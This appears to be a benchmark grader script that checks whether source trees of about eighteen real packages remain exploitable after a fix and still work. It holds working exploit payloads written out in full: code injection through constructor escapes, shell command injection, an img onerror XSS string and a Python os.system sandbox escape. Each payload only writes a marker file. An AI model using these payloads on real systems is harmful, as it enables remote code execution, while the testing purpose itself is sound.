// One case, one tree: prints {"exploitable":bool,"works":bool,"notes":{...}}.
// node run.mjs CASE TREE   (CASE without its -first/-second ending names the oracle)
import { spawnSync } from 'node:child_process';
import fs from 'node:fs';
import Module, { createRequire } from 'node:module';
import os from 'node:os';
import path from 'node:path';

const [id, tree] = [process.argv[2], fs.realpathSync(process.argv[3])];
const scratch = fs.mkdtempSync(path.join(os.tmpdir(), 'oracle-'));
const mark = path.join(scratch, 'pwned');
const hit = () => { const yes = fs.existsSync(mark); fs.rmSync(mark, { force: true }); return yes; };
const load = file => createRequire(path.join(tree, 'x.js'))(path.join(tree, file));
const attempt = async work => { try { return await work(); } catch (error) { return { threw: `${error?.name}: ${String(error?.message).split('\n')[0]}`.slice(0, 160) }; } };
const within = (ms, start) => new Promise(resolve => { const t = setTimeout(() => resolve({ timeout: true }), ms); start(value => { clearTimeout(t); resolve(value); }); });
/** Load a file with a private function also exported. The rest of its text is untouched. */
const withPrivate = (file, name) => {
  const full = path.join(tree, file); const module = new Module(full); module.filename = full; module.paths = Module._nodeModulePaths(path.dirname(full));
  module._compile(`${fs.readFileSync(full, 'utf8')}\nmodule.exports.__private = ${name};`, full); return module.exports.__private;
};
const TOOLS = createRequire(new URL('../../../../package.json', import.meta.url));
/** Bundle TypeScript that needs a browser, and give it one. */
async function dom(entry) {
  const { JSDOM } = createRequire(process.env.ORACLE_JSDOM)('jsdom');
  const window = new JSDOM('<!doctype html><body></body>').window;
  // jsdom loads no images, so record what a browser would act on: an element with
  // a handler, parsed from a string into the live document.
  const live = [];
  const setter = Object.getOwnPropertyDescriptor(window.Element.prototype, 'innerHTML');
  Object.defineProperty(window.Element.prototype, 'innerHTML', { ...setter, set(value) { setter.set.call(this, value); if (this.ownerDocument.defaultView && this.querySelector('[onerror]')) live.push(String(value)); } });
  for (const key of ['document', 'DOMParser', 'HTMLElement', 'HTMLTextAreaElement', 'HTMLInputElement', 'Element', 'Node', 'Event', 'CustomEvent']) globalThis[key] = window[key];
  globalThis.window = window;
  let api;
  if (entry) {
    const out = path.join(scratch, 'bundle.cjs');
    const { contents, resolveDir } = entry;
    await TOOLS('esbuild').build({ stdin: { contents, resolveDir: path.join(tree, resolveDir), loader: 'ts' }, bundle: true, format: 'cjs', platform: 'node', outfile: out, logLevel: 'silent' });
    api = createRequire(out)(out);
  }
  return { window, live, api };
}
const python = code => {
  const interpreter = path.join(process.env.ORACLE_VENV ?? '', '.venv/bin/python');
  const child = spawnSync(interpreter, ['-B', '-c', code], { cwd: scratch, env: { ...process.env, TREE: tree, MARK: mark }, encoding: 'utf8', timeout: 60_000 });
  const line = child.stdout.trim().split('\n').at(-1);
  try { return JSON.parse(line); } catch { throw new Error(`python: ${child.stderr.slice(-300)}`); }
};
const IMG = '<img src=x onerror=alert(1)>';

const oracles = {
  async 'irisnet-crypto-2019'() {
    const Utils = load('util/utils.js');
    const f = function () {}; f.toString = () => `(require=>{globalThis.process.getBuiltinModule('fs').writeFileSync(${JSON.stringify(mark)},'')})()`;
    await attempt(() => Utils.sortObjectKeys({ f }));
    const sorted = await attempt(() => Utils.sortObjectKeys({ b: 2, a: { d: 1, c: 'x' }, f: () => 7 }));
    return { exploitable: hit(), works: JSON.stringify(sorted) === '{"a":{"c":"x","d":"1"},"b":"2"}' && sorted.f() === 7, notes: { sorted } };
  },
  async 'nobelprize-2021'() {
    const Parser = await attempt(() => { const api = load('lib/index.js'); return api.Parser ?? api; });
    if (Parser.threw) return { exploitable: false, works: false, notes: Parser };
    await attempt(() => new Parser(`{laureates: require('fs').writeFileSync(${JSON.stringify(mark)},'')}`));
    const data = { laureates: [{ fullName: { en: 'Ada' }, birth: { place: { country: { en: 'UK' } } }, nobelPrizes: [{ awardYear: '1999', category: { en: 'Peace' } }] }] };
    const found = await attempt(() => new Parser(JSON.stringify(data)).inYear(1999));
    return { exploitable: hit(), works: found[0]?.name === 'Ada', notes: { found } };
  },
  async 'p4-2022'() {
    const bin = path.join(scratch, 'p4'); fs.writeFileSync(bin, '#!/bin/sh\necho "ran $@"\n', { mode: 0o755 }); process.env.PATH = `${scratch}:${process.env.PATH}`;
    const p4 = await attempt(() => load('p4.js'));
    if (p4.threw) return { exploitable: false, works: false, notes: p4 };
    await within(3000, done => p4.run('edit', `x; touch ${mark}`, done));
    const out = await within(3000, done => p4.edit('file.txt', (error, stdout) => done({ error, stdout })));
    return { exploitable: hit(), works: out.stdout?.trim() === 'ran edit file.txt', notes: out };
  },
  async 'growl-2017'() {
    const growl = load('lib/growl.js');
    const attack = await attempt(() => within(1500, done => growl(`$(touch ${mark})`, { exec: 'echo' }, () => done({ called: true }))));
    const called = await attempt(() => within(1500, done => growl('hello', { exec: 'echo' }, error => done({ called: true, error }))));
    return { exploitable: hit(), works: called.called === true && !called.error, notes: { attack, called, documented: "growl('Email sent', function(){ ... })" } };
  },
  async 'gry-2020'() {
    console.log = () => undefined;
    const Gry = load('lib/index.js'); const repo = path.join(scratch, 'repo'); fs.mkdirSync(repo);
    for (const args of [['init', '-q', '-b', 'main'], ['config', 'user.name', 'o'], ['config', 'user.email', 'o@example.invalid']]) spawnSync('git', args, { cwd: repo });
    fs.writeFileSync(path.join(repo, 'a'), '1');
    const git = new Gry(repo); const call = (name, ...args) => within(4000, done => git[name](...args, (error, out) => done({ ok: !error, out: String(error ?? out).split('\n')[0] })));
    const add = await call('add'); const commit = await call('commit', 'first commit'); const branch = await call('branch'); const list = await call('checkout', '-b topic');
    fs.writeFileSync(path.join(repo, 'a'), '2'); await call('add'); await call('commit', `$(touch ${mark})`);
    return { exploitable: hit(), works: add.ok && commit.ok && branch.ok && list.ok, notes: { add, commit, branch, checkout: list } };
  },
  async 'mobile-icon-resizer-2016'() {
    const ratio = withPrivate('lib/resize.js', 'getSizeFromRatio');
    const js = `process.getBuiltinModule('fs').writeFileSync(${JSON.stringify(mark)},'')`;
    const tries = {};
    for (const [name, text] of Object.entries({ plain: js, constructor: `cos.constructor(${JSON.stringify(js)})()`, assigned: `f = cos.constructor(${JSON.stringify(js)}); f()` })) { tries[name] = await attempt(() => ratio({ size: 100, ratio: text })); tries[name] = { outcome: tries[name]?.threw ?? 'ran', wrote: hit() }; }
    return { exploitable: Object.values(tries).some(each => each.wrote), works: ratio({ size: 100, ratio: '3/4' }) === 75, notes: tries };
  },
  async 'mongo-express-2019'() {
    const bson = load('lib/bson.js'); const body = `process.getBuiltinModule('fs').writeFileSync(${JSON.stringify(mark)},'')`; const tries = {};
    for (const [name, text] of Object.entries({
      published: `this.constructor.constructor("return process")().getBuiltinModule('fs').writeFileSync(${JSON.stringify(mark)},'')`,
      saferEval: `(function(){const process = clearImmediate.constructor("return process;")(); return ${body}})()`,
      ObjectId: `{a: ObjectId.constructor("return process")().getBuiltinModule('fs').writeFileSync(${JSON.stringify(mark)},'')}`,
    })) { const out = await attempt(() => bson.toBSON(text)); tries[name] = { outcome: out?.threw ?? 'ran', wrote: hit() }; }
    const doc = await attempt(() => bson.toBSON('{a: 1, id: ObjectId("526ddf5a9f610ffd26000001")}'));
    return { exploitable: Object.values(tries).some(each => each.wrote), works: doc?.a === 1 && String(doc.id) === '526ddf5a9f610ffd26000001', notes: tries };
  },
  async 'bassmaster-2014'() {
    globalThis.__mark = () => fs.writeFileSync(mark, '');
    const ask = requests => within(3000, done => load('lib/batch.js').config({}).handler({ payload: { requests }, headers: {}, server: { inject: (options, reply) => reply({ statusCode: 200, headers: {}, result: options.url === '/item' ? { id: '55', nested: { id: '66' } } : { url: options.url } }) } }, done));
    const get = path => ({ method: 'get', path });
    await attempt(() => ask([get('/item'), get('/x/$0.id;__mark()')]));
    const exploitable = hit(); const flat = await attempt(() => ask([get('/item'), get('/x/$0.id')])); const nested = await attempt(() => ask([get('/item'), get('/x/$0.nested.id')]));
    return { exploitable, works: flat[1]?.url === '/x/55', notes: { flat, nested } };
  },
  async 'ckeditor-wordcount-2023'() {
    const { live, window } = await dom();
    const text = fs.readFileSync(path.join(tree, 'wordcount/plugin.js'), 'utf8');
    const body = /function strip\(html\) \{[^]*?\n {12}\}\n/.exec(text)[0];
    const strip = new Function('document', 'DOMParser', 'filter', 'bbcodePluginLoaded', `${body}; return strip;`)(window.document, window.DOMParser, html => html, false);
    strip(`a${IMG}`);
    return { exploitable: live.length > 0, works: strip('<p>one <b>two</b></p>') === 'one two', notes: { live } };
  },
  async 'emoji-button-2021'() {
    const { live, api } = await dom({ resolveDir: 'src', contents: "export { EmojiPreview } from './preview'; export { TinyEmitter } from 'tiny-emitter';" });
    const show = emoji => { const p = new api.EmojiPreview(new api.TinyEmitter(), {}); const root = p.render(); p.showPreview(emoji); return root; };
    show({ emoji: `x">${IMG}`, custom: true, name: 'n' }); const url = live.splice(0).length > 0; show({ emoji: 'a', name: IMG }); const name = live.splice(0).length > 0;
    return { exploitable: url || name, works: show({ emoji: 'a', name: 'smile' }).textContent === 'asmile', notes: { url, name } };
  },
  async 'paste-markdown-2021'() {
    const entry = fs.readdirSync(path.join(tree, 'src')).includes('paste-markdown-table.ts') ? './paste-markdown-table' : './index';
    const { live, api, window } = await dom({ resolveDir: 'src', contents: `export * from '${entry}';` });
    const paste = html => { const field = window.document.createElement('textarea'); window.document.body.append(field); window.document.execCommand = () => false; api.install(field); const event = new window.Event('paste', { cancelable: true }); event.clipboardData = { types: ['text/html'], getData: type => (type === 'text/html' ? html : '') }; field.dispatchEvent(event); return field.value; };
    paste(`<table><tr><th>a</th></tr></table>${IMG}`); const value = paste('<table><tr><th>a</th><th>b</th></tr><tr><td>1</td><td>2</td></tr></table>');
    return { exploitable: live.length > 0, works: /a \| b\n-- \| --\n1 \| 2/.test(value), notes: { value } };
  },
  async 'nbdime-2021'() {
    const text = /function buildSelect\([^]*?\n\}\n/.exec(fs.readFileSync(path.join(tree, 'packages/nbdime/src/common/util.ts'), 'utf8'))[0];
    fs.mkdirSync(path.join(scratch, 'n')); fs.writeFileSync(path.join(scratch, 'n/f.ts'), `export ${text}`);
    const js = TOOLS('esbuild').transformSync(`export ${text}`, { loader: 'ts', format: 'cjs' }).code; const { live } = await dom(); const module = { exports: {} }; new Function('module', 'exports', js)(module, module.exports);
    module.exports.buildSelect([IMG]); const select = module.exports.buildSelect(['foo', 'bar']);
    return { exploitable: live.length > 0, works: [...select.options].map(each => each.value).join() === 'foo,bar', notes: { live } };
  },
  async 'javascript-deobfuscator-2024'() {
    const out = path.join(scratch, 'd.cjs');
    await TOOLS('esbuild').build({ stdin: { contents: "export { deobfuscate } from './index';", resolveDir: path.join(tree, 'src'), loader: 'ts' }, bundle: true, format: 'cjs', platform: 'node', outfile: out, logLevel: 'silent' });
    const { deobfuscate } = createRequire(out)(out); const code = `process.getBuiltinModule('fs').writeFileSync(${JSON.stringify(mark).replaceAll('"', "'")},'')`; const tries = {};
    for (const [name, text] of Object.entries({ quote: `x = 'a' + '"+${code.replaceAll("'", "\\'")}+"';`, backslash: `x = 'a\\\\' + ${JSON.stringify(`+${code}//`)};`, single: `x = "a" + "'+${code}+'";` })) { const r = await attempt(() => deobfuscate(text)); tries[name] = { outcome: r?.threw ?? 'ran', wrote: hit() }; }
    const plain = await attempt(() => deobfuscate("console.log('a' + 'b', 1 + 2);"));
    return { exploitable: Object.values(tries).some(each => each.wrote), works: /ab/.test(plain) && /3/.test(plain), notes: { tries, plain } };
  },
  async 'eve-2018'() { return python(`
import os,sys,json,importlib.util
sys.path.insert(0,os.environ['TREE'])
s=importlib.util.spec_from_file_location('p',os.environ['TREE']+'/eve/io/mongo/parser.py')
src=open(s.origin).read().replace('from eve.utils import str_to_date','')
m=type(sys)('p');exec(compile(src,s.origin,'exec'),m.__dict__)
k=os.environ['MARK'];note=[]
for q in ['a == ObjectId("\\' + (open(\\'%s\\',\\'w\\') and \\'\\') + \\'")'%k]:
  try: m.parse(q)
  except Exception as e: note.append(repr(e)[:120])
x=os.path.exists(k)
from bson import ObjectId
from datetime import datetime
w=m.parse('a == ObjectId("4f4644fbc88e20212c000000")')=={'a':ObjectId('4f4644fbc88e20212c000000')} and m.parse('b > datetime(2012, 11, 9)')=={'b':{'$gt':datetime(2012,11,9)}}
print(json.dumps(dict(exploitable=x,works=w,notes=note)))`); },
  async 'joblib-2022'() { return python(`
import os,sys,json
sys.path.insert(0,os.environ['TREE'])
from joblib import Parallel,delayed
k=os.environ['MARK'];note={}
cmd='open(%r,"w") and 2'%k
sub="[c for c in ().__class__.__base__.__subclasses__() if c.__name__=='_wrap_close'][0].__init__.__globals__['system']('touch %s') or 2"%k
for n,p in dict(plain=cmd,imported="__import__('os').system('touch %s') or 2"%k,subclasses=sub).items():
  try: Parallel(n_jobs=2,backend='threading',pre_dispatch=p)(delayed(abs)(-i) for i in range(4)); r='ran'
  except Exception as e: r=repr(e)[:90]
  note[n]=[r,os.path.exists(k)]
  if os.path.exists(k): os.remove(k)
w=Parallel(n_jobs=2,backend='threading',pre_dispatch='2*n_jobs')(delayed(abs)(-i) for i in range(4))==[0,1,2,3]
print(json.dumps(dict(exploitable=any(v[1] for v in note.values()),works=w,notes=note)))`); },
  async 'searchor-2022'() { return python(`
import os,sys,json
sys.path.insert(0,os.environ['TREE']+'/src')
import searchor.history; searchor.history.update=lambda *a,**k:None
from searchor.main import cli
from click.testing import CliRunner
k=os.environ['MARK']
CliRunner().invoke(cli,['search','Google',"' + str(__import__('pathlib').Path('%s').touch()) + '"%k])
x=os.path.exists(k)
r=CliRunner().invoke(cli,['search','Google','hello'])
print(json.dumps(dict(exploitable=x,works='google' in r.output and 'hello' in r.output,notes=r.output)))`); },
  async 'redshift-connector-2026'() { return python(`
import os,sys,json
sys.path.insert(0,os.environ['TREE'])
from redshift_connector.utils.type_utils import vector_in
k=os.environ['MARK'];d=("open('%s','w')"%k).encode()
try: vector_in(d,0,len(d))
except Exception as e: pass
print(json.dumps(dict(exploitable=os.path.exists(k),works=vector_in(b'1 2 3',0,5)==[1,2,3])))`); },
  async 'django-haystack-2026'() { return python(`
import os,sys,json
sys.path.insert(0,os.environ['TREE'])
from django.conf import settings
settings.configure(HAYSTACK_CONNECTIONS={'default':{'ENGINE':'haystack.backends.simple_backend.SimpleEngine'}},INSTALLED_APPS=[],DATABASES={})
import django;django.setup()
from haystack.backends.elasticsearch_backend import ElasticsearchSearchBackend as B
k=os.environ['MARK'];B._to_python(None,"open('%s','w')"%k)
print(json.dumps(dict(exploitable=os.path.exists(k),works=B._to_python(None,'[1, 2]')==[1,2] and B._to_python(None,'plain')=='plain')))`); },
};

const oracle = oracles[id] ?? oracles[id.replace(/-(?:first|second)$/, '')];
try {
  if (!oracle) throw new Error('no oracle');
  process.on('uncaughtException', () => undefined);
  const { exploitable, works, notes } = await oracle();
  process.stdout.write(`${JSON.stringify({ exploitable, works: Boolean(works), notes })}\n`, () => { fs.rmSync(scratch, { recursive: true, force: true }); process.exit(0); });
} catch (error) {
  process.stdout.write(`${JSON.stringify({ broken: String(error.stack).slice(0, 500) })}\n`, () => process.exit(2));
}
